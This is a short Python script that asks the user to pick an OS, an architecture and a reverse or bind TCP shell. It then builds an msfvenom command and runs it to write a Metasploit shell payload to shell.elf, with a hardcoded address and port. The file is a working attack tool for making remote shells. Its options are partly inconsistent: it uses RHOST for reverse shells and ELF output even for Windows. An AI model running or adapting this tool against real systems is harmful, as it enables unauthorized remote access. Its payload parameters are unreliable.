#!/bin/python3

import os

command = "msfvenom -p"

def user_choice(options):
    while True:
        index = 0
        for item in options:
            index += 1
            print(f"{index}: {item}")
        try:
            user_input = int(input("Enter your choice: "))
            if command == "msfvenom -p":
                return f"{command} {options[user_input-1]}"

            return f"{command}/{options[user_input-1]}"
        except:
            print(f"Input not ok! Try entering a number from 1-{len(options)}")



options = ["linux", "windows"]
command = user_choice(options)

options = ["x64", "x86"]
command = user_choice(options)

options = ["shell_reverse_tcp", "shell_bind_tcp"]
command = user_choice(options)

command = f"{command} RHOST=10.186.40.67 LPORT=1234 -f elf > shell.elf"

print("Generating shell...")

os.system(command)

print(command)
